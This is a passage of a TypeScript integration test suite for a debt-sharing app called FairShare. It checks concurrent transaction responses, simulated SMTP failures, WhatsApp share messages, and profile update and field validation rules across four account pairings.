            amount: 180,
            currency: 'USD',
            reason: 'Concurrent competing response',
          }),
          request(server).post('/api/transactions/respond-online').send({
            responderUsername: uRespB,
            senderUsername: uRespA,
            actionType: 'REJECT',
            transactionId: racePendingTxId,
            amount: 180,
            currency: 'USD',
            reason: 'Concurrent competing response 2',
          }),
        ]);

        const okResp = respond5.filter((r) => r.status === 200);
        const conflictResp = respond5.filter((r) => r.status === 409);

        expect(okResp.length).toBe(1);
        expect(conflictResp.length).toBe(4);
      });

      it('survives simulated SMTP timeout with HTTP 504 and SMTP failure with HTTP 502 with zero server crashes', async () => {
        const smtpTs = Date.now();
        const toEmail = `timeout_test_${smtpTs}@fairshare-test.org`;
        const toUname = `usr_to_${String(smtpTs).slice(-8)}`;
        const regTo = await request(server).post('/api/auth/register-init').send({
          username: toUname,
          email: toEmail,
          password: 'TestPass#2026!',
          name: 'Timeout User',
        });
        expect([200, 201]).toContain(regTo.status);
        const toUser = regTo.body.user.id;
        const timeoutRes = await request(server)
          .post('/api/auth/send-verification-otp')
          .send({ email: toEmail, userId: toUser })
          .set('x-simulate-smtp-timeout', 'true')
          .set('x-bypass-cooldown', 'true');

        expect(timeoutRes.status).toBe(504);
        expect(timeoutRes.body.success).toBe(false);
        expect(timeoutRes.body.timeout).toBe(true);
        expect(timeoutRes.body.code).toBeUndefined();

        const failEmail = `fail_test_${smtpTs}@fairshare-test.org`;
        const failUname = `usr_fl_${String(smtpTs).slice(-8)}`;
        const regFail = await request(server).post('/api/auth/register-init').send({
          username: failUname,
          email: failEmail,
          password: 'TestPass#2026!',
          name: 'Fail User',
        });
        expect([200, 201]).toContain(regFail.status);
        const failUser = regFail.body.user.id;
        const failureRes = await request(server)
          .post('/api/auth/send-verification-otp')
          .send({ email: failEmail, userId: failUser })
          .set('x-simulate-smtp-failure', 'true')
          .set('x-bypass-cooldown', 'true');

        expect(failureRes.status).toBe(502);
        expect(failureRes.body.success).toBe(false);
        expect(failureRes.body.smtpError).toBe(true);
        expect(failureRes.body.code).toBeUndefined();

        // Recovery: subsequent healthy OTP send on normal transport succeeds and verifies cleanly
        const recoverSend = await request(server)
          .post('/api/auth/send-verification-otp')
          .send({ email: failEmail, userId: failUser })
          .set('x-bypass-cooldown', 'true');
        expect(recoverSend.status).toBe(200);
        expect(recoverSend.body.success).toBe(true);
        const recCode = await fetchTestOtp(failEmail, recoverSend.body?.code);
        expect(recCode).toBeTruthy();
        const recoverConf = await request(server)
          .post('/api/auth/confirm-verify-email-otp')
          .send({ email: failEmail, userId: failUser, otp: recCode });
        expect(recoverConf.status).toBe(200);
        expect(recoverConf.body.success).toBe(true);
      });

      it('generates isolated single-transaction WhatsApp share messages symmetrically across WAY 1, WAY 2, WAY 3, and WAY 4 without bulk dumping', async () => {
        const waTs = Date.now();
        // Register Online Parent & Friends (Online A, Online B) + Synced Sub-Accounts (Sub A, Sub B)
        const waRegA = {
          username: `wa_rega_${String(waTs).slice(-6)}`,
          email: `wa_rega_${waTs}@example.com`,
          password: 'Password123!',
          name: 'WA Online A',
          id: '' as string | undefined,
        };
        const waRegB = {
          username: `wa_regb_${String(waTs).slice(-6)}`,
          email: `wa_regb_${waTs}@example.com`,
          password: 'Password123!',
          name: 'WA Online B',
          id: '' as string | undefined,
        };
        const rA = await request(server).post('/api/auth/register-init').send(waRegA);
        const rB = await request(server).post('/api/auth/register-init').send(waRegB);
        expect([200, 201]).toContain(rA.status);
        expect([200, 201]).toContain(rB.status);
        waRegA.id = rA.body.user.id;
        waRegB.id = rB.body.user.id;
        await verifyTestUserOtp(waRegA.email, waRegA.id);
        await verifyTestUserOtp(waRegB.email, waRegB.id);

        const waSubA = {
          id: `acc_wa_suba_${waTs}`,
          username: `wa_suba_${String(waTs).slice(-6)}`,
          email: `wa_suba_${waTs}@example.com`,
          password: 'Password123!',
          name: 'WA Sub A',
          emailVerified: true,
          mode: 'ONLINE' as const,
          avatarColor: 'from-emerald-500 to-teal-600',
          createdAt: new Date().toISOString(),
        };
        const waSubB = {
          id: `acc_wa_subb_${waTs}`,
          username: `wa_subb_${String(waTs).slice(-6)}`,
          email: `wa_subb_${waTs}@example.com`,
          password: 'Password123!',
          name: 'WA Sub B',
          emailVerified: true,
          mode: 'ONLINE' as const,
          avatarColor: 'from-blue-500 to-indigo-600',
          createdAt: new Date().toISOString(),
        };
        const syncSubARes = await request(server).post('/api/sync/accounts').send({
          userId: waRegA.id,
          accounts: [waSubA],
        });
        if (Array.isArray(syncSubARes.body?.accounts)) {
          const mA = syncSubARes.body.accounts.find((a: any) => a?.username === waSubA.username);
          if (mA?.id) waSubA.id = mA.id;
        }
        const syncSubBRes = await request(server).post('/api/sync/accounts').send({
          userId: waRegB.id,
          accounts: [waSubB],
        });
        if (Array.isArray(syncSubBRes.body?.accounts)) {
          const mB = syncSubBRes.body.accounts.find((a: any) => a?.username === waSubB.username);
          if (mB?.id) waSubB.id = mB.id;
        }
        await verifyTestUserOtp(waSubA.email, waSubA.id);
        await verifyTestUserOtp(waSubB.email, waSubB.id);

        await Promise.all([
          ensureFriends({ id: waRegA.id, username: waRegA.username }, { id: waRegB.id, username: waRegB.username }),
          ensureFriends({ id: waSubA.id, username: waSubA.username }, { id: waSubB.id, username: waSubB.username }),
          ensureFriends({ id: waRegA.id, username: waRegA.username }, { id: waSubB.id, username: waSubB.username }),
          ensureFriends({ id: waSubA.id, username: waSubA.username }, { id: waRegB.id, username: waRegB.username }),
        ]);
        for (const uid of [waRegA.id, waRegB.id, waSubA.id, waSubB.id]) {
          await request(server).post('/api/test/seed-wallet-cash').send({
            userId: uid,
            accountId: uid,
            mode: 'ONLINE',
            walletCash: 5000,
            currency: 'USD',
          });
        }

        // WAY 1: Online <-> Online Transaction (300 USD with due date)
        const txW1Id = `tx_w1_wa_${waTs}`;
        const createW1 = await request(server).post('/api/transactions/create-online').set('x-bypass-cooldown', 'true').send({
          senderUserId: waRegA.id,
          senderUsername: waRegA.username,
          senderName: waRegA.name,
          targetUsername: waRegB.username,
          transaction: {
            id: txW1Id,
            contactName: `@${waRegB.username}`,
            signedAmount: -300,
            originalAmount: 300,
            originalCurrency: 'USD',
            category: 'Shopping',
            flowType: 'YOU_PAID_THEM',
            date: new Date().toISOString(),
            dueDate: '2026-12-30T12:00:00Z',
            note: 'Loan for new phone W1',
          },
        });
        expect(createW1.status).toBe(200);
        await request(server).post('/api/transactions/respond-online').send({
          responderUsername: waRegB.username,
          senderUsername: waRegA.username,
          actionType: 'CONFIRM',
          transactionId: txW1Id,
        });

        // WAY 2: Sub <-> Sub Transaction (150 SAR, Debtor side view)
        const txW2Id = `tx_w2_wa_${waTs}`;
        const createW2 = await request(server).post('/api/transactions/create-online').set('x-bypass-cooldown', 'true').send({
          senderUserId: waSubA.id,
          senderUsername: waSubA.username,
          senderName: waSubA.name,
          targetUsername: waSubB.username,
          transaction: {
            id: txW2Id,
            contactName: `@${waSubB.username}`,
            signedAmount: -convertToBase(150, 'SAR'),
            originalAmount: 150,
            originalCurrency: 'SAR',
            category: 'Family',
            flowType: 'YOU_PAID_THEM',
            date: new Date().toISOString(),
            note: 'دفعة مشتريات فرعية W2',
          },
        });
        expect(createW2.status).toBe(200);
        await request(server).post('/api/transactions/respond-online').send({
          responderUsername: waSubB.username,
          senderUsername: waSubA.username,
          actionType: 'CONFIRM',
          transactionId: txW2Id,
        });

        // WAY 3: Online Creditor <-> Sub Debtor Transaction (50 EUR)
        const txW3Id = `tx_w3_wa_${waTs}`;
        const createW3 = await request(server).post('/api/transactions/create-online').set('x-bypass-cooldown', 'true').send({
          senderUserId: waRegA.id,
          senderUsername: waRegA.username,
          senderName: waRegA.name,
          targetUsername: waSubB.username,
          transaction: {
            id: txW3Id,
            contactName: `@${waSubB.username}`,
            signedAmount: -convertToBase(50, 'EUR'),
            originalAmount: 50,
            originalCurrency: 'EUR',
            category: 'Travel',
            flowType: 'YOU_PAID_THEM',
            date: new Date().toISOString(),
            note: 'Travel split W3',
          },
        });
        expect(createW3.status).toBe(200);
        await request(server).post('/api/transactions/respond-online').send({
          responderUsername: waSubB.username,
          senderUsername: waRegA.username,
          actionType: 'CONFIRM',
          transactionId: txW3Id,
        });

        // WAY 4: Sub Creditor <-> Online Debtor Transaction (1200 USD, settled via server)
        const txW4Id = `tx_w4_wa_${waTs}`;
        const createW4 = await request(server).post('/api/transactions/create-online').set('x-bypass-cooldown', 'true').send({
          senderUserId: waSubA.id,
          senderUsername: waSubA.username,
          senderName: waSubA.name,
          targetUsername: waRegB.username,
          transaction: {
            id: txW4Id,
            contactName: `@${waRegB.username}`,
            signedAmount: -1200,
            originalAmount: 1200,
            originalCurrency: 'USD',
            category: 'Business',
            flowType: 'YOU_PAID_THEM',
            date: new Date().toISOString(),
            note: 'Business inventory W4',
          },
        });
        expect(createW4.status).toBe(200);
        await request(server).post('/api/transactions/respond-online').send({
          responderUsername: waRegB.username,
          senderUsername: waSubA.username,
          actionType: 'CONFIRM',
          transactionId: txW4Id,
        });
        await request(server).post('/api/ledger/settle').send({
          transactionId: txW4Id,
          creditorUsername: waSubA.username,
          payerUsername: waRegB.username,
          amount: 1200,
        });

        // Pull actual synchronized transactions from the server for each Way
        const [pullRegA, pullSubB, pullSubA] = await Promise.all([
          request(server).get(`/api/sync/pull?userId=${waRegA.id}&mode=ONLINE`),
          request(server).get(`/api/sync/pull?userId=${waSubB.id}&mode=ONLINE`),
          request(server).get(`/api/sync/pull?userId=${waSubA.id}&mode=ONLINE`),
        ]);

        const way1Tx = (pullRegA.body.transactions || []).find((t: any) => t.id === txW1Id);
        const way2Tx = (pullSubB.body.transactions || []).find((t: any) => t.id === txW2Id || t.originalTxId === txW2Id);
        const way3Tx = (pullRegA.body.transactions || []).find((t: any) => t.id === txW3Id);
        const way4Tx = (pullSubA.body.transactions || []).find((t: any) => t.id === txW4Id);

        expect(way1Tx).toBeDefined();
        expect(way2Tx).toBeDefined();
        expect(way3Tx).toBeDefined();
        expect(way4Tx).toBeDefined();
        expect(way4Tx.settled).toBe(true);

        // Assertions on live pulled server transactions
        const way1Msg = generateTransactionWhatsAppMessage(way1Tx, waRegB.username, true);
        expect(way1Msg).toContain('تفاصيل المعاملة المالية');
        expect(way1Msg).toContain(waRegB.username);
        expect(way1Msg).toContain('دين لك');
        expect(way1Msg).toContain('٣٠٠');
        expect(way1Msg).toContain('موعد الاستحقاق');
        expect(way1Msg).not.toContain('Travel split W3'); // Pure isolation from other Reg A transaction
        expect(way1Msg).not.toContain('إجمالي ما استلمته منك');

        const way2Msg = generateTransactionWhatsAppMessage(way2Tx, waSubA.username, true);
        expect(way2Msg).toContain('دين عليك');
        expect(way2Msg).toContain('١٥٠');
        expect(way2Msg).not.toContain(waRegB.username); // Pure isolation from Way 1

        const way3Msg = generateTransactionWhatsAppMessage(way3Tx, waSubB.username, false);
        expect(way3Msg).toContain('Financial Transaction Details via FairShare');
        expect(way3Msg).toContain(waSubB.username);
        expect(way3Msg).toContain('Debt owed to you');
        expect(way3Msg).toContain('50');
        expect(way3Msg).not.toContain('Loan for new phone W1');

        const way4Msg = generateTransactionWhatsAppMessage(way4Tx, waRegB.username, false);
        expect(way4Msg).toContain('Settled');
        expect(way4Msg).toContain('1,200');
        expect(way4Msg).not.toContain('دفعة مشتريات فرعية W2');

        // URL safety verification on server-pulled transaction
        const waUrl = generateTransactionWhatsAppUrl(way1Tx, waRegB.username, true);
        expect(waUrl.startsWith('https://wa.me/?text=')).toBe(true);
        expect(waUrl).not.toContain(' ');
      });
    });

    describe('19. Profile Update (Name, AvatarColor, Age, Phone) Across The 4 Ways Matrix', () => {
      const profTs = Date.now();

      test('WAY 1: Online Creditor <---> Online Debtor Profile Update and Successful Persistence', async () => {
        // Register Online Creditor
        const credUser = {
          username: `w1_cred_user_${profTs.toString().slice(-6)}`,
          email: `w1_cred_${profTs}@fairshare-test.org`,
          password: 'Cred#Password2026!',
          name: 'Initial Creditor Name',
        };
        const credReg = await request(server).post('/api/auth/register-init').send(credUser);
        expect([200, 201]).toContain(credReg.status);
        const credId = credReg.body.user.id;

        // Register Online Debtor
        const debUser = {
          username: `w1_deb_user_${profTs.toString().slice(-6)}`,
          email: `w1_deb_${profTs}@fairshare-test.org`,
          password: 'Deb#Password2026!',
          name: 'Initial Debtor Name',
        };
        const debReg = await request(server).post('/api/auth/register-init').send(debUser);
        expect([200, 201]).toContain(debReg.status);
        const debId = debReg.body.user.id;

        // Update Online Creditor Profile (Change Name, AvatarColor, Age, Phone - Username unchanged)
        const credUpdateRes = await request(server).post('/api/auth/update-profile').send({
          userId: credId,
          username: credUser.username,
          name: 'Dr. Ahmad Creditor (VIP)',
          phone: '+96170111222',
          age: 34,
          avatarColor: 'from-amber-500 to-orange-600',
        });
        expect(credUpdateRes.status).toBe(200);
        expect(credUpdateRes.body.success).toBe(true);
        expect(credUpdateRes.body.user.name).toBe('Dr. Ahmad Creditor (VIP)');
        expect(credUpdateRes.body.user.username).toBe(credUser.username); // Username NOT altered!
        expect(credUpdateRes.body.user.phone).toBe('+96170111222');
        expect(credUpdateRes.body.user.age).toBe(34);
        expect(credUpdateRes.body.user.avatarColor).toBe('from-amber-500 to-orange-600');

        // Confirm credentials and username login remain intact
        const credLogin = await request(server).post('/api/auth/login').send({
          identifier: credUser.username,
          password: credUser.password,
        });
        expect(credLogin.status).toBe(200);
        expect(credLogin.body.user.name).toBe('Dr. Ahmad Creditor (VIP)');
        expect(credLogin.body.user.phone).toBe('+96170111222');
        expect(credLogin.body.user.age).toBe(34);
        expect(credLogin.body.user.avatarColor).toBe('from-amber-500 to-orange-600');

        // Update Online Debtor Profile
        const debUpdateRes = await request(server).post('/api/auth/update-profile').send({
          userId: debId,
          username: debUser.username,
          name: 'Eng. Sami Debtor (Partner)',
          phone: '+96170333444',
          age: 29,
          avatarColor: 'from-purple-500 to-indigo-600',
        });
        expect(debUpdateRes.status).toBe(200);
        expect(debUpdateRes.body.success).toBe(true);
        expect(debUpdateRes.body.user.name).toBe('Eng. Sami Debtor (Partner)');
        expect(debUpdateRes.body.user.username).toBe(debUser.username);
        expect(debUpdateRes.body.user.phone).toBe('+96170333444');
        expect(debUpdateRes.body.user.age).toBe(29);
        expect(debUpdateRes.body.user.avatarColor).toBe('from-purple-500 to-indigo-600');
      });

      test('WAY 2: Sub-Account Creditor <---> Sub-Account Debtor Profile Update and Successful Persistence', async () => {
        const ownerId = `owner_w2_${profTs}`;
        const subCred: UserAccount = {
          id: `acc_sub_cred_${profTs}`,
          name: 'Sub Creditor Initial',
          username: `w2_sub_cred_${profTs.toString().slice(-6)}`,
          email: `w2_sub_cred_${profTs}@fairshare-test.org`,
          phone: '+96101111000',
          age: 25,
          avatarColor: 'from-emerald-500 to-teal-600',
          createdAt: new Date().toISOString(),
          mode: 'ONLINE',
        };
        const subDeb: UserAccount = {
          id: `acc_sub_deb_${profTs}`,
          name: 'Sub Debtor Initial',
          username: `w2_sub_deb_${profTs.toString().slice(-6)}`,
          email: `w2_sub_deb_${profTs}@fairshare-test.org`,
          phone: '+96101222000',
          age: 26,
          avatarColor: 'from-teal-500 to-cyan-600',
          createdAt: new Date().toISOString(),
          mode: 'ONLINE',
        };

        // Sync initial sub-accounts
        const syncRes = await request(server).post('/api/sync/accounts').send({
          userId: ownerId,
          accounts: [subCred, subDeb],
        });
        expect(syncRes.status).toBe(200);

        // Update Sub Creditor Profile
        const subCredUpd = await request(server).post('/api/auth/update-profile').send({
          userId: subCred.id,
          username: subCred.username,
          name: 'Sub Creditor Advanced Name',
          phone: '+96170555666',
          age: 40,
          avatarColor: 'from-rose-500 to-pink-600',
        });
        expect(subCredUpd.status).toBe(200);
        expect(subCredUpd.body.success).toBe(true);
        expect(subCredUpd.body.user.name).toBe('Sub Creditor Advanced Name');
        expect(subCredUpd.body.user.username).toBe(subCred.username);
        expect(subCredUpd.body.user.phone).toBe('+96170555666');
        expect(subCredUpd.body.user.age).toBe(40);
        expect(subCredUpd.body.user.avatarColor).toBe('from-rose-500 to-pink-600');

        // Update Sub Debtor Profile
        const subDebUpd = await request(server).post('/api/auth/update-profile').send({
          userId: subDeb.id,
          username: subDeb.username,
          name: 'Sub Debtor Verified Label',
          phone: '+96170777888',
          age: 33,
          avatarColor: 'from-blue-600 to-indigo-700',
        });
        expect(subDebUpd.status).toBe(200);
        expect(subDebUpd.body.success).toBe(true);
        expect(subDebUpd.body.user.name).toBe('Sub Debtor Verified Label');
        expect(subDebUpd.body.user.username).toBe(subDeb.username);
        expect(subDebUpd.body.user.phone).toBe('+96170777888');
        expect(subDebUpd.body.user.age).toBe(33);
        expect(subDebUpd.body.user.avatarColor).toBe('from-blue-600 to-indigo-700');

        // Verify persisted profile in server database via /api/auth/me
        const [meSubCred, meSubDeb] = await Promise.all([
          request(server).get(`/api/auth/me?userId=${encodeURIComponent(subCred.id)}`),
          request(server).get(`/api/auth/me?userId=${encodeURIComponent(subDeb.id)}`),
        ]);
        expect(meSubCred.status).toBe(200);
        expect(meSubCred.body.user.name).toBe('Sub Creditor Advanced Name');
        expect(meSubCred.body.user.username).toBe(subCred.username);
        expect(meSubCred.body.user.phone).toBe('+96170555666');
        expect(meSubCred.body.user.age).toBe(40);
        expect(meSubCred.body.user.avatarColor).toBe('from-rose-500 to-pink-600');
        expect(meSubDeb.status).toBe(200);
        expect(meSubDeb.body.user.name).toBe('Sub Debtor Verified Label');
        expect(meSubDeb.body.user.username).toBe(subDeb.username);
        expect(meSubDeb.body.user.phone).toBe('+96170777888');
        expect(meSubDeb.body.user.age).toBe(33);
        expect(meSubDeb.body.user.avatarColor).toBe('from-blue-600 to-indigo-700');
      });

      test('WAY 3: Online Creditor <---> Sub-Account Debtor Profile Update and Successful Persistence', async () => {
        // Online Creditor
        const w3Cred = {
          username: `w3_onl_cred_${profTs.toString().slice(-6)}`,
          email: `w3_onl_cred_${profTs}@fairshare-test.org`,
          password: 'W3Cred#Password2026!',
          name: 'W3 Initial Online Creditor',
        };
        const credReg = await request(server).post('/api/auth/register-init').send(w3Cred);
        expect([200, 201]).toContain(credReg.status);

        // Sub Debtor
        const w3SubDeb: UserAccount = {
          id: `acc_w3_sub_${profTs}`,
          name: 'W3 Initial Sub Debtor',
          username: `w3_sub_deb_${profTs.toString().slice(-6)}`,
          email: `w3_sub_deb_${profTs}@fairshare-test.org`,
          avatarColor: 'from-emerald-500 to-teal-600',
          createdAt: new Date().toISOString(),
          mode: 'ONLINE',
        };
        await request(server).post('/api/sync/accounts').send({
          userId: `owner_w3_${profTs}`,
          accounts: [w3SubDeb],
        });

        // Update Online Creditor
        const credUpd = await request(server).post('/api/auth/update-profile').send({
          userId: credReg.body.user.id,
          username: w3Cred.username,
          name: 'W3 Executive Creditor',
          phone: '+96170888999',
          age: 45,
          avatarColor: 'from-emerald-600 to-teal-700',
        });
        expect(credUpd.status).toBe(200);
        expect(credUpd.body.user.name).toBe('W3 Executive Creditor');
        expect(credUpd.body.user.username).toBe(w3Cred.username);
        expect(credUpd.body.user.phone).toBe('+96170888999');
        expect(credUpd.body.user.age).toBe(45);
        expect(credUpd.body.user.avatarColor).toBe('from-emerald-600 to-teal-700');

        // Update Sub Debtor
        const debUpd = await request(server).post('/api/auth/update-profile').send({
          userId: w3SubDeb.id,
          username: w3SubDeb.username,
          name: 'W3 Business Debtor',
          phone: '+96170999000',
          age: 38,
          avatarColor: 'from-violet-500 to-purple-700',
        });
        expect(debUpd.status).toBe(200);
        expect(debUpd.body.user.name).toBe('W3 Business Debtor');
        expect(debUpd.body.user.username).toBe(w3SubDeb.username);
        expect(debUpd.body.user.phone).toBe('+96170999000');
        expect(debUpd.body.user.age).toBe(38);
        expect(debUpd.body.user.avatarColor).toBe('from-violet-500 to-purple-700');

        const [meW3Cred, meW3Deb] = await Promise.all([
          request(server).get(`/api/auth/me?userId=${encodeURIComponent(credReg.body.user.id)}`),
          request(server).get(`/api/auth/me?userId=${encodeURIComponent(w3SubDeb.id)}`),
        ]);
        expect(meW3Cred.status).toBe(200);
        expect(meW3Cred.body.user.name).toBe('W3 Executive Creditor');
        expect(meW3Cred.body.user.phone).toBe('+96170888999');
        expect(meW3Cred.body.user.age).toBe(45);
        expect(meW3Deb.status).toBe(200);
        expect(meW3Deb.body.user.name).toBe('W3 Business Debtor');
        expect(meW3Deb.body.user.phone).toBe('+96170999000');
        expect(meW3Deb.body.user.age).toBe(38);
      });

      test('WAY 4: Sub-Account Creditor <---> Online Debtor Profile Update and Successful Persistence', async () => {
        // Sub Creditor
        const w4SubCred: UserAccount = {
          id: `acc_w4_sub_${profTs}`,
          name: 'W4 Initial Sub Creditor',
          username: `w4_sub_cred_${profTs.toString().slice(-6)}`,
          email: `w4_sub_cred_${profTs}@fairshare-test.org`,
          avatarColor: 'from-emerald-500 to-teal-600',
          createdAt: new Date().toISOString(),
          mode: 'ONLINE',
        };
        await request(server).post('/api/sync/accounts').send({
          userId: `owner_w4_${profTs}`,
          accounts: [w4SubCred],
        });

        // Online Debtor
        const w4OnlDeb = {
          username: `w4_onl_deb_${profTs.toString().slice(-6)}`,
          email: `w4_onl_deb_${profTs}@fairshare-test.org`,
          password: 'W4Deb#Password2026!',
          name: 'W4 Initial Online Debtor',
        };
        const debReg = await request(server).post('/api/auth/register-init').send(w4OnlDeb);
        expect([200, 201]).toContain(debReg.status);

        // Update Sub Creditor
        const subCredUpd = await request(server).post('/api/auth/update-profile').send({
          userId: w4SubCred.id,
          username: w4SubCred.username,
          name: 'W4 Super Creditor',
          phone: '+96171123456',
          age: 50,
          avatarColor: 'from-cyan-500 to-blue-600',
        });
        expect(subCredUpd.status).toBe(200);
        expect(subCredUpd.body.user.name).toBe('W4 Super Creditor');
        expect(subCredUpd.body.user.username).toBe(w4SubCred.username);
        expect(subCredUpd.body.user.phone).toBe('+96171123456');
        expect(subCredUpd.body.user.age).toBe(50);
        expect(subCredUpd.body.user.avatarColor).toBe('from-cyan-500 to-blue-600');

        // Update Online Debtor
        const onlDebUpd = await request(server).post('/api/auth/update-profile').send({
          userId: debReg.body.user.id,
          username: w4OnlDeb.username,
          name: 'W4 Reliable Debtor',
          phone: '+96171654321',
          age: 31,
          avatarColor: 'from-teal-400 to-emerald-600',
        });
        expect(onlDebUpd.status).toBe(200);
        expect(onlDebUpd.body.user.name).toBe('W4 Reliable Debtor');
        expect(onlDebUpd.body.user.username).toBe(w4OnlDeb.username);
        expect(onlDebUpd.body.user.phone).toBe('+96171654321');
        expect(onlDebUpd.body.user.age).toBe(31);
        expect(onlDebUpd.body.user.avatarColor).toBe('from-teal-400 to-emerald-600');

        const [meW4Cred, meW4Deb] = await Promise.all([
          request(server).get(`/api/auth/me?userId=${encodeURIComponent(w4SubCred.id)}`),
          request(server).get(`/api/auth/me?userId=${encodeURIComponent(debReg.body.user.id)}`),
        ]);
        expect(meW4Cred.status).toBe(200);
        expect(meW4Cred.body.user.name).toBe('W4 Super Creditor');
        expect(meW4Cred.body.user.phone).toBe('+96171123456');
        expect(meW4Cred.body.user.age).toBe(50);
        expect(meW4Deb.status).toBe(200);
        expect(meW4Deb.body.user.name).toBe('W4 Reliable Debtor');
        expect(meW4Deb.body.user.phone).toBe('+96171654321');
        expect(meW4Deb.body.user.age).toBe(31);
      });
    });

    describe('20. The 4-Way Strict Field Validation & Boundary Invariants (Name, Age, Phone, Username, Email, Password)', () => {
      const valTs = Date.now();

      test('WAY 1: Online Creditor & Debtor Field Length & Boundary Validations', async () => {
        // 1. Name boundaries: rejects < 2, rejects > 50
        const badNameShort = await request(server).post('/api/auth/register-init').send({
          username: `w1_bn_s_${valTs.toString().slice(-6)}`,
          email: `w1_bn_s_${valTs}@fairshare-test.org`,
          password: 'Valid#Pass2026!',
          name: 'A', // 1 char
        });
        expect(badNameShort.status).toBe(400);
        expect(badNameShort.body.error).toMatch(/حرفين|characters/i);

        const badNameLong = await request(server).post('/api/auth/register-init').send({
          username: `w1_bn_l_${valTs.toString().slice(-6)}`,
          email: `w1_bn_l_${valTs}@fairshare-test.org`,
          password: 'Valid#Pass2026!',
          name: 'A'.repeat(51), // 51 chars
        });
        expect(badNameLong.status).toBe(400);
        expect(badNameLong.body.error).toMatch(/50/);

        // 2. Age boundaries: rejects < 8, rejects > 100, rejects float
        const badAgeYoung = await request(server).post('/api/auth/register-init').send({
          username: `w1_ba_y_${valTs.toString().slice(-6)}`,
          email: `w1_ba_y_${valTs}@fairshare-test.org`,
          password: 'Valid#Pass2026!',
          name: 'Young User',
          age: 7,
        });
        expect(badAgeYoung.status).toBe(400);
        expect(badAgeYoung.body.error).toMatch(/8/);

        const badAgeOld = await request(server).post('/api/auth/register-init').send({
          username: `w1_ba_o_${valTs.toString().slice(-6)}`,
          email: `w1_ba_o_${valTs}@fairshare-test.org`,
          password: 'Valid#Pass2026!',
          name: 'Old User',
          age: 101,
        });
        expect(badAgeOld.status).toBe(400);
        expect(badAgeOld.body.error).toMatch(/100/);

        const badAgeFloat = await request(server).post('/api/auth/register-init').send({
          username: `w1_ba_f_${valTs.toString().slice(-6)}`,
          email: `w1_ba_f_${valTs}@fairshare-test.org`,
          password: 'Valid#Pass2026!',
          name: 'Float Age User',
          age: 25.5,
        });
        expect(badAgeFloat.status).toBe(400);
        expect(badAgeFloat.body.error).toMatch(/صحيح|whole number/i);

        // 3. Phone boundaries: rejects < 7 digits, rejects > 15 digits
        const badPhoneShort = await request(server).post('/api/auth/register-init').send({
          username: `w1_bp_s_${valTs.toString().slice(-6)}`,
          email: `w1_bp_s_${valTs}@fairshare-test.org`,
          password: 'Valid#Pass2026!',
          name: 'Short Phone',
          phone: '123456', // 6 digits
        });
        expect(badPhoneShort.status).toBe(400);
        expect(badPhoneShort.body.error).toMatch(/7/);

        const badPhoneLong = await request(server).post('/api/auth/register-init').send({
          username: `w1_bp_l_${valTs.toString().slice(-6)}`,
          email: `w1_bp_l_${valTs}@fairshare-test.org`,
          password: 'Valid#Pass2026!',
          name: 'Long Phone',
          phone: '1234567890123456', // 16 digits
        });
        expect(badPhoneLong.status).toBe(400);
        expect(badPhoneLong.body.error).toMatch(/15/);

        // 4. Successful registration with boundary valid values (Age 8, Age 100, Phone 7 digits, Phone 15 digits, Name 2 chars, Name 50 chars)
        const validCred = await request(server).post('/api/auth/register-init').send({
          username: `w1_v_cred_${valTs.toString().slice(-6)}`,
          email: `w1_v_cred_${valTs}@fairshare-test.org`,
          password: 'Valid#Cred2026!',
          name: 'Ab', // Exactly 2 chars
          age: 8, // Exactly min age
          phone: '+1234567', // Exactly 7 digits
        });
        expect([200, 201]).toContain(validCred.status);
        expect(validCred.body.user.name).toBe('Ab');
        expect(validCred.body.user.age).toBe(8);

        const validDeb = await request(server).post('/api/auth/register-init').send({
          username: `w1_v_deb_${valTs.toString().slice(-6)}`,
          email: `w1_v_deb_${valTs}@fairshare-test.org`,
          password: 'Valid#Deb2026!',
          name: 'X'.repeat(50), // Exactly 50 chars
          age: 100, // Exactly max age
          phone: '+123456789012345', // Exactly 15 digits
        });
        expect([200, 201]).toContain(validDeb.status);
        expect(validDeb.body.user.name).toBe('X'.repeat(50));
        expect(validDeb.body.user.age).toBe(100);
      });

      test('WAY 2: Sub-Account Creditor & Debtor Validation and Profile Limits', async () => {
        const ownerId = `owner_v_w2_${valTs}`;
        const subAcc1: UserAccount = {
          id: `acc_sub_v1_${valTs}`,
          name: 'Valid Sub 1',
          username: `w2_sub_v1_${valTs.toString().slice(-6)}`,
          email: `w2_sub_v1_${valTs}@fairshare-test.org`,
          phone: '+96170123456',
          age: 22,
          avatarColor: 'from-emerald-500 to-teal-600',
          createdAt: new Date().toISOString(),
          mode: 'ONLINE',
        };
        const syncRes = await request(server).post('/api/sync/accounts').send({
          userId: ownerId,
          accounts: [subAcc1],
        });
        expect(syncRes.status).toBe(200);

        // Profile update on sub-account: reject invalid boundaries
        const badUpdAge = await request(server).post('/api/auth/update-profile').send({
          userId: subAcc1.id,
          username: subAcc1.username,
          age: 6, // < 8
        });
        expect(badUpdAge.status).toBe(400);

        const badUpdPhone = await request(server).post('/api/auth/update-profile').send({
          userId: subAcc1.id,
          username: subAcc1.username,
          phone: '999', // < 7 digits
        });
        expect(badUpdPhone.status).toBe(400);

        const badUpdName = await request(server).post('/api/auth/update-profile').send({
          userId: subAcc1.id,
          username: subAcc1.username,
          name: 'Z'.repeat(55), // > 50 chars
        });
        expect(badUpdName.status).toBe(400);

        // Valid boundary update
        const goodUpd = await request(server).post('/api/auth/update-profile').send({
          userId: subAcc1.id,
          username: subAcc1.username,
          name: 'Ali', // valid
          age: 99, // valid
          phone: '+96170987654', // valid
        });
        expect(goodUpd.status).toBe(200);
        expect(goodUpd.body.user.name).toBe('Ali');
        expect(goodUpd.body.user.age).toBe(99);
      });

      test('WAY 3: Online Creditor <---> Sub-Account Debtor Cross-Origin Field Rules', async () => {
        const w3OnlUser = {
          username: `w3_onl_v_${valTs.toString().slice(-6)}`,
          email: `w3_onl_v_${valTs}@fairshare-test.org`,
          password: 'Valid#W3Pass2026!',
          name: 'Online Creditor Valid',
          age: 40,
          phone: '+96170444555',
        };
        const regOnl = await request(server).post('/api/auth/register-init').send(w3OnlUser);
        expect([200, 201]).toContain(regOnl.status);

        // Attempt invalid profile update on Online Creditor
        const badOnlUpd = await request(server).post('/api/auth/update-profile').send({
          userId: regOnl.body.user.id,
          username: w3OnlUser.username,
          age: 105, // > 100
        });
        expect(badOnlUpd.status).toBe(400);

        // Valid update
        const goodOnlUpd = await request(server).post('/api/auth/update-profile').send({
          userId: regOnl.body.user.id,
          username: w3OnlUser.username,
          age: 42,
          name: 'Dr. Valid Creditor',
        });
        expect(goodOnlUpd.status).toBe(200);
        expect(goodOnlUpd.body.user.name).toBe('Dr. Valid Creditor');
